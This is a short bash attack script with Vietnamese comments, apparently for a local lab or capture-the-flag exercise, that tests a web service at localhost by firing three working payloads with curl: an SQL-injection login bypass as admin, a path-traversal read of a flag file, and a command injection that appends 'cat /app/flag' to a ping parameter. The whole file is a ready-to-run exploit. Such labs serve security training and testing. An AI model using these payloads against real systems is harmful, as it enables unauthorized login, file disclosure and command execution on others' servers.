#!/usr/bin/env bash
# Kich ban tan cong cho Linux / Docker (attacker container).
# Windows local (khong Docker): dung attack.py (khong phu thuoc bash/cat).
set -u

TARGET="${TARGET:-http://127.0.0.1:5000}"
got_flag=0

printf '==================================================\n'
printf '[*] Attack target: %s\n' "$TARGET"
printf '==================================================\n'

printf '\n[1] SQL injection - login bypass (/login)\n'
resp="$(curl -sS --max-time 5 -X POST "$TARGET/login" \
  --data-urlencode "username=admin' -- " \
  --data-urlencode "password=wrong" 2>&1)"
if printf '%s' "$resp" | grep -q "Welcome admin"; then
  printf '[+] VULN: bypassed login as admin (auth bypass)\n'
else
  printf '[-] Login bypass failed/blocked\n'
fi

printf '\n[2] Path traversal - doc flag qua /download\n'
resp="$(curl -sS --max-time 5 --get "$TARGET/download" --data-urlencode "file=../flag" 2>&1)"
flag="$(printf '%s' "$resp" | grep -oE 'FLAG\{[^}]*\}' | head -n 1 || true)"
if [ -n "$flag" ]; then
  printf '[+] VULN: leaked flag via path traversal: %s\n' "$flag"
  got_flag=1
else
  printf '[-] Path traversal failed/blocked (no flag in response)\n'
fi

printf '\n[3] Command injection - /ping?host=127.0.0.1; cat /app/flag\n'
resp="$(curl -sS --max-time 8 --get "$TARGET/ping" --data-urlencode "host=127.0.0.1; cat /app/flag" 2>&1)"
flag="$(printf '%s' "$resp" | grep -oE 'FLAG\{[^}]*\}' | head -n 1 || true)"
if [ -n "$flag" ]; then
  printf '[+] VULN: leaked flag via command injection: %s\n' "$flag"
  got_flag=1
else
  printf '[-] Command injection failed/blocked (no flag in response)\n'
fi

printf '\n'
if [ "$got_flag" -eq 1 ]; then
  printf '==> RESULT: service is VULNERABLE (flag leaked)\n'
  exit 0
fi
printf '==> RESULT: no flag leaked (service looks protected)\n'
exit 1
